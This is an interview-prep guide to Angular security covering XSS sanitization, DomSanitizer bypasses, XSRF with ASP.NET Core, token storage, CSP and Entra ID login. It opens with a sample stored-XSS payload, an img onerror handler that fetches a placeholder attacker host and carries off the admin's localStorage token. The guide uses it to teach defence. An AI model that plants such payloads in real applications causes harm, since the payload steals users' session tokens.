# Security in Angular

> Type: A · Level: Mid · Asked in: frontend, full stack, lead · Checked on: 2026-12-22

## Why this exists

A customer types this as their name: `<img src=x onerror="fetch('https://bad.site?t='+localStorage.token)">`. An admin later opens the customer list. If the page puts that name into the DOM as raw HTML, the browser runs the code. The attacker now has the admin's token from `localStorage`.

This attack is called **cross-site scripting (XSS)**. Angular blocks most of it for you. But a developer can turn the protection off with one wrong line. Interviewers ask how Angular protects you, where the gaps are and where the token should live.

## The idea in plain words

Think of a bank's cash counter. The cashier does not trust any note just because a customer handed it over. Every note goes through the checking machine. A fake note is rejected, even if it looks real.

- The notes are values that come from users or the API.
- The checking machine is Angular's **sanitizer**.
- A manager can sign a slip to accept a note without the machine. That is `bypassSecurityTrust...`. It is allowed, but the manager is now responsible.

**Sanitization** means cleaning a value so it cannot run code in the page. Angular treats every value as untrusted by default.

In the browser, Angular protects against XSS. It also helps against **CSRF (cross-site request forgery)**, where another site makes the user's browser send a request with their cookie. Everything else, like who may see which data, must be checked by the .NET API.

## How it works

1. **Interpolation is escaped.** `{{ customer.name }}` puts the value in as text. `<script>` shows up as the characters `<script>` on screen. It never runs.
2. **Property bindings are sanitized by context.** Angular knows four security contexts:
   - **HTML**, for `[innerHTML]`. Angular removes `<script>` tags and attributes like `onerror`.
   - **Style**, for `[style]` bindings. Since Angular 10, Angular no longer changes styles, because modern browsers do not run code from CSS.
   - **URL**, for `[href]` and `[src]` on links and images. A `javascript:` URL becomes `unsafe:javascript:...`.
   - **Resource URL**, for code that the browser will load, like `<iframe src>` or `<script src>`. Angular does not accept a normal string here at all. It throws an error.
3. **Templates are compiled at build time.** With AOT, a user's text never becomes template code. So `{{ }}` typed by a user is not run.
4. **DomSanitizer** lets you mark a value as safe with `bypassSecurityTrustHtml`, `bypassSecurityTrustUrl`, `bypassSecurityTrustResourceUrl` and others. Angular then skips its check. Use this only for values you control or have checked.
5. **Direct DOM access is not protected.** `ElementRef.nativeElement.innerHTML = x` and `document.write` skip Angular. No sanitizer runs.
6. **XSRF protection.** If the server sets a cookie named `XSRF-TOKEN`, `HttpClient` sends its value in an `X-XSRF-TOKEN` header. It does this on POST, PUT, PATCH and DELETE to relative URLs. The .NET API checks that the header and cookie match.

```mermaid
flowchart TD
    V[Value from user or API] --> B{How is it bound?}
    B -->|"{{ value }}"| T[Escaped as text: safe]
    B -->|"[innerHTML]"| S[Sanitizer removes scripts]
    B -->|"[href], [src]"| U[Unsafe URLs get the unsafe: prefix]
    B -->|"iframe [src]"| R[Error unless marked trusted]
    B -->|nativeElement.innerHTML| D[No check: dangerous]
```

## Code you would write at work

**Showing rich text from the API safely:**

```typescript
@Component({
  selector: 'app-product-description',
  // Angular sanitizes innerHTML: <b> and <p> stay, <script> and onerror are removed
  template: `<div [innerHTML]="description()"></div>`,
})
export class ProductDescriptionComponent {
  description = input.required<string>();
}
```

**Trusting a URL only after checking it yourself:**

```typescript
export class VideoComponent {
  private sanitizer = inject(DomSanitizer);
  videoId = input.required<string>();

  embedUrl = computed(() => {
    const id = this.videoId();
    // allow only a plain YouTube id, never a full URL from the user
    if (!/^[A-Za-z0-9_-]{11}$/.test(id)) return null;
    return this.sanitizer.bypassSecurityTrustResourceUrl(`https://www.youtube.com/embed/${id}`);
  });
}
// template: @if (embedUrl(); as url) { <iframe [src]="url"></iframe> }
```

**Cleaning HTML in code, without trusting it:**

```typescript
// returns a cleaned string; use it when you must build HTML in TypeScript
const clean = this.sanitizer.sanitize(SecurityContext.HTML, userHtml);
```

**XSRF settings that match the ASP.NET Core antiforgery setup** (Angular 15 and later):

```typescript
provideHttpClient(
  // these are the default names; ASP.NET Core sets HeaderName = "X-XSRF-TOKEN" to match
  withXsrfConfiguration({ cookieName: 'XSRF-TOKEN', headerName: 'X-XSRF-TOKEN' })
)
```

**Checking a return URL after login**, so the app cannot be used as an open redirect:

```typescript
const returnUrl = this.route.snapshot.queryParamMap.get('returnUrl') ?? '/';
// accept only paths inside our app, not https://bad.site or //bad.site
const safe = returnUrl.startsWith('/') && !returnUrl.startsWith('//') ? returnUrl : '/';
this.router.navigateByUrl(safe);
```

**Login with Microsoft Entra ID** (formerly Azure AD) uses the MSAL library. A short setup:

```typescript
// packages: @azure/msal-browser and @azure/msal-angular
providers: [
  { provide: MSAL_INSTANCE, useFactory: () => new PublicClientApplication({
      auth: { clientId: '<app-client-id>', authority: 'https://login.microsoftonline.com/<tenant-id>' },
  }) },
  // MsalInterceptor adds the access token to calls listed in its protected resource map
  { provide: HTTP_INTERCEPTORS, useClass: MsalInterceptor, multi: true },
]
```

A real MSAL setup also needs the interceptor and guard config tokens. Follow the MSAL Angular docs for your version.

## Version notes

| Version | How it works there | What to say in the interview |
| --- | --- | --- |
| AngularJS 1.x | `$sce` (Strict Contextual Escaping) protects bindings. `ng-bind-html` needs the `ngSanitize` module. The expression sandbox was removed in 1.6, because it never stopped attacks. If the server puts user text inside an AngularJS template, `{{ }}` in that text can run. | "In AngularJS, mixing server templates with user input led to template injection." |
| Angular 2 to 10 | The sanitizer, `DomSanitizer` and the four contexts arrive in Angular 2. XSRF support comes with `HttpClientXsrfModule`. AOT becomes the default build in Angular 9. | "The model has been the same since Angular 2: untrusted by default." |
| Angular 11 to 15 | Angular supports **Trusted Types**, a browser feature that blocks unsafe DOM writes. Standalone apps use `withXsrfConfiguration` and `withNoXsrfProtection` (Angular 15). | "We can turn on Trusted Types with a CSP header." |
| Angular 16 to 18 | `CSP_NONCE` token and the `ngCspNonce` attribute let Angular's inline styles work with a strict Content Security Policy. | "Angular can use a nonce, so we can block inline scripts with CSP." |
| Angular 19 and later | The CLI can create a hash-based Content Security Policy for the index page (`autoCsp` option, first as a preview). Check the docs for your version. | "The CLI helps write a strict CSP now. The sanitizer works the same way." |

## Interview questions

### Q1. How does Angular protect against XSS?

**Say this first:** Angular treats every value as untrusted. Interpolation escapes HTML, so it shows as text. Bindings like `[innerHTML]` and `[href]` are sanitized for their context, so scripts and `javascript:` URLs are removed. Templates are compiled at build time, so user input never becomes template code.

<details>
<summary>Deeper answer</summary>

There are three kinds of XSS:
- **Stored:** a script is saved in the database, like the customer name above.
- **Reflected:** a script comes from the URL and is put in the page.
- **DOM-based:** front-end code writes untrusted data into the DOM.

Angular's binding model stops most of these. The gaps are:
- `bypassSecurityTrust...` on untrusted values.
- Direct DOM writes with `nativeElement.innerHTML` or jQuery.
- Server-side templates that mix user input into Angular templates.
- Old libraries that write HTML themselves.

The .NET API should also validate input and encode output. Defence in layers is safer than one check.

</details>

**Follow-ups:**
- What are the three types of XSS?
- Does Angular sanitize `Renderer2.setProperty(el, 'innerHTML', x)`? (No. It writes to the DOM directly.)

**Avoid saying:** "Angular is fully XSS-proof." It is safe by default, but developers can turn the protection off.

### Q2. What is DomSanitizer, and when is it safe to bypass it?

**Say this first:** DomSanitizer is the Angular service that cleans values. Its `bypassSecurityTrust` methods tell Angular a value is safe and should not be checked. I use them only for values my own code builds or has checked, like a YouTube embed URL built from a validated id.

<details>
<summary>Deeper answer</summary>

The methods are `bypassSecurityTrustHtml`, `bypassSecurityTrustStyle`, `bypassSecurityTrustScript`, `bypassSecurityTrustUrl` and `bypassSecurityTrustResourceUrl`.

A common bad use: a developer sees "WARNING: sanitizing HTML stripped some content" in the console. To hide it, they wrap API data in `bypassSecurityTrustHtml`. That reopens the XSS hole.

Better choices:
- Let Angular sanitize. It keeps safe tags like `<b>` and `<a>`.
- Use `sanitizer.sanitize(SecurityContext.HTML, value)` to clean HTML in code.
- Ask the API to send plain text or a safe format like Markdown, and render it with a trusted library.

In code reviews, every `bypassSecurityTrust` call should have a comment that says why it is safe.

</details>

**Follow-ups:**
- Why does `<iframe [src]="url">` throw an error with a normal string? (It is a resource URL context. Angular needs a trusted value there.)

**Avoid saying:** "I use `bypassSecurityTrustHtml` whenever `innerHTML` removes something." That turns the protection off.

### Q3. Where should an Angular app keep the JWT token?

**Say this first:** There is no perfect place, so it is a trade-off. `localStorage` is easy, but any XSS bug can read it. A safer common setup keeps the access token in memory and the refresh token in an HttpOnly, Secure cookie. The safest setup is the BFF pattern, where the browser never sees the tokens.

<details>
<summary>Deeper answer</summary>

| Place | Can JavaScript read it? | Survives a page refresh? | Main risk |
| --- | --- | --- | --- |
| `localStorage` | Yes | Yes | XSS can steal it |
| `sessionStorage` | Yes | Only in the same tab | XSS can steal it |
| Memory (a service) | Only your running code | No, so use a refresh cookie | Short-lived only |
| HttpOnly cookie | No | Yes | CSRF, so add SameSite and antiforgery |

**BFF** means Backend for Frontend. A small .NET server next to the Angular app does the login and keeps the tokens. The browser gets only an HttpOnly session cookie. The BFF adds the token when it calls the APIs.

Many real projects use `localStorage`. It is fine to say that, if you also say the risk and what you would improve. More detail is on the page [Authentication: JWT bearer, cookies and refresh tokens](../05-aspnet-core/authentication-jwt-bearer-cookies-refresh-tokens.md).

</details>

**Follow-ups:**
- If the token is in memory, how does the user stay logged in after a refresh? (Call the refresh endpoint at startup. The HttpOnly cookie goes with it.)
- What is the BFF pattern?

**Avoid saying:** "localStorage is safe because other sites cannot read it." XSS code runs on your own site.

### Q4. How does XSRF protection work between Angular and ASP.NET Core?

**Say this first:** CSRF matters when the API uses cookies for login, because the browser sends cookies by itself. The .NET API sets an `XSRF-TOKEN` cookie that JavaScript can read. Angular's HttpClient copies it into an `X-XSRF-TOKEN` header on POST, PUT, PATCH and DELETE. The API checks that the header matches.

<details>
<summary>Deeper answer</summary>

Another site cannot read your cookie, so it cannot set the header. Its forged request fails the check.

Details people miss:
- HttpClient adds the header only for relative URLs, like `/api/orders`. For a full URL to another domain, it does not.
- GET and HEAD requests do not get the header. GET calls must not change data.
- On the .NET side, set `HeaderName = "X-XSRF-TOKEN"` in `AddAntiforgery`. The cookie must not be HttpOnly, because Angular must read it.

If the API uses a JWT in the `Authorization` header and no cookie, CSRF is not a risk. The browser does not add that header by itself. The page [CORS, antiforgery and security headers](../05-aspnet-core/cors-antiforgery-and-security-headers.md) shows the .NET side.

</details>

**Follow-ups:**
- Why is the XSRF cookie not HttpOnly?
- What does `SameSite=Lax` do?

**Avoid saying:** "CORS protects against CSRF." CORS controls who can read responses. A forged form post can still reach the server.

### Q5. Are route guards enough to protect admin pages?

**Say this first:** No. Guards only control what the Angular app shows. Anyone can open DevTools, change code or call the API with Postman. The .NET API must check every request with `[Authorize]` and roles or policies.

<details>
<summary>Deeper answer</summary>

Guards are for user experience. They stop a normal user from landing on a page that will fail. They can also stop a lazy route's code from loading, with `canMatch`.

The real security is on the server:
- Check authentication on every API call.
- Check permissions for every action, like "can this user edit this order?".
- Check data access. User A must not read user B's order by changing the id in the URL. This bug is called **IDOR (Insecure Direct Object Reference)**.

</details>

**Follow-ups:**
- What is IDOR?
- Can you hide admin code from normal users? (Lazy load it behind `canMatch`. Still, never put secrets in it.)

**Avoid saying:** "The user cannot see the page, so the data is safe." The API is the gate, not the page.

### Q6. Can you keep an API key in `environment.ts`?

**Say this first:** No secret can be kept in Angular code. Everything in `environment.ts` goes into the JavaScript bundle, and anyone can read it in the browser. Secrets belong on the server, for example in Azure Key Vault, and the .NET API uses them.

<details>
<summary>Deeper answer</summary>

Some keys are meant to be public, like a Google Maps browser key. Those are limited by domain on the provider's side. Keys for payment gateways, email services or databases must never reach the browser.

If the Angular app needs a third-party service with a secret key, call it through your .NET API. The API adds the key on the server side.

</details>

**Follow-ups:**
- How do you give different API URLs per environment? (Environment files at build time, or a `config.json` loaded at startup.)

**Avoid saying:** "We minify the code, so the key is hidden." Minified code is still readable.

### Q7. What is a Content Security Policy, and how does it help an Angular app?

**Say this first:** A Content Security Policy (CSP) is an HTTP header that tells the browser which scripts, styles and other sources may load. With a strict CSP, an injected inline script does not run, even if XSS gets through. It is a second wall after Angular's sanitizer.

<details>
<summary>Deeper answer</summary>

A simple example sent by the server:

```text
Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'; frame-ancestors 'none'
```

Angular adds some inline styles at runtime. For a strict policy, Angular 16 and later supports a **nonce**: a random value the server puts in the header and in the page. You pass it to Angular with `ngCspNonce` on the root element or the `CSP_NONCE` token.

**Trusted Types** is a browser feature you turn on with CSP. It blocks direct writes like `innerHTML = string` unless the value comes from an approved policy. Angular supports it, so it catches DOM XSS in your code and in libraries.

`frame-ancestors 'none'` also stops **clickjacking**, where another site shows your app inside a hidden frame.

</details>

**Follow-ups:**
- Who sets the CSP header? (The server: ASP.NET Core middleware, IIS, Azure Front Door or the hosting service.)
- What is clickjacking?

**Avoid saying:** "CSP is set in Angular code." It is an HTTP header, or a meta tag in `index.html`.

### Q8. How do you add Microsoft Entra ID (Azure AD) login to an Angular app?

**Say this first:** I use MSAL Angular, Microsoft's library. It does the OAuth 2.0 Authorization Code flow with PKCE, which is the safe flow for single-page apps. `MsalGuard` protects routes, and `MsalInterceptor` adds the access token to calls to our .NET API.

<details>
<summary>Deeper answer</summary>

Steps:
1. Register the Angular app and the .NET API in Entra ID.
2. Give the Angular app permission to call the API, with a scope like `api://<api-id>/access_as_user`.
3. Configure MSAL with the client id and tenant.
4. Map the API URL to that scope in the interceptor config.
5. In the .NET API, validate the token with `Microsoft.Identity.Web` and protect controllers with `[Authorize]`.

**PKCE** (Proof Key for Code Exchange) adds a one-time secret to the login flow. Someone who steals the login code cannot use it. The older implicit flow, which put tokens in the URL, is no longer recommended.

</details>

**Follow-ups:**
- Why is the implicit flow not recommended any more?
- Where does MSAL keep tokens? (In session storage by default. It can be set to local storage or memory.)

**Avoid saying:** "We send the username and password to our API and it calls Azure AD." That skips the safe browser login flow.

## Mistakes in real projects

1. **`bypassSecurityTrustHtml` on API data** to hide a console warning. Fix: let Angular sanitize, or clean it with `sanitizer.sanitize`.
2. **jQuery or `nativeElement.innerHTML`** in an Angular app. Fix: use bindings, or sanitize before writing.
3. **Secrets in `environment.ts`.** Fix: keep them in Azure Key Vault and use them only in the .NET API.
4. **Trusting guards for security.** Fix: check roles and data access in the API on every call.
5. **Token sent to every URL by the interceptor.** Fix: add it only for your own API's URLs.

## Compare with

| | XSS | CSRF |
| --- | --- | --- |
| What the attacker does | Runs their script inside your page | Makes the user's browser send a request with their cookie |
| Needs | A place where untrusted data becomes code | Cookie-based login |
| Angular helps with | Sanitizer and escaping | XSRF header from `HttpClient` |
| Server helps with | Validation, encoding, CSP header | Antiforgery check, SameSite cookies |

## Where I used this

- Did your app show HTML from the API or a rich text editor? How did you keep it safe?
- Where did your app keep the token? What would you change today?
- Did a security scan or audit find an issue in your Angular app? How did you fix it?
- Did you set up Entra ID login with MSAL, or another identity provider?

## Remember this

- Angular treats every value as untrusted. `{{ }}` escapes, `[innerHTML]` sanitizes.
- `bypassSecurityTrust...` turns the check off. Use it only for values you checked.
- `nativeElement.innerHTML` and jQuery skip Angular's protection.
- Token storage is a trade-off: memory plus HttpOnly refresh cookie, or BFF, is safer than `localStorage`.
- Guards are for user experience. The .NET API must check every request.
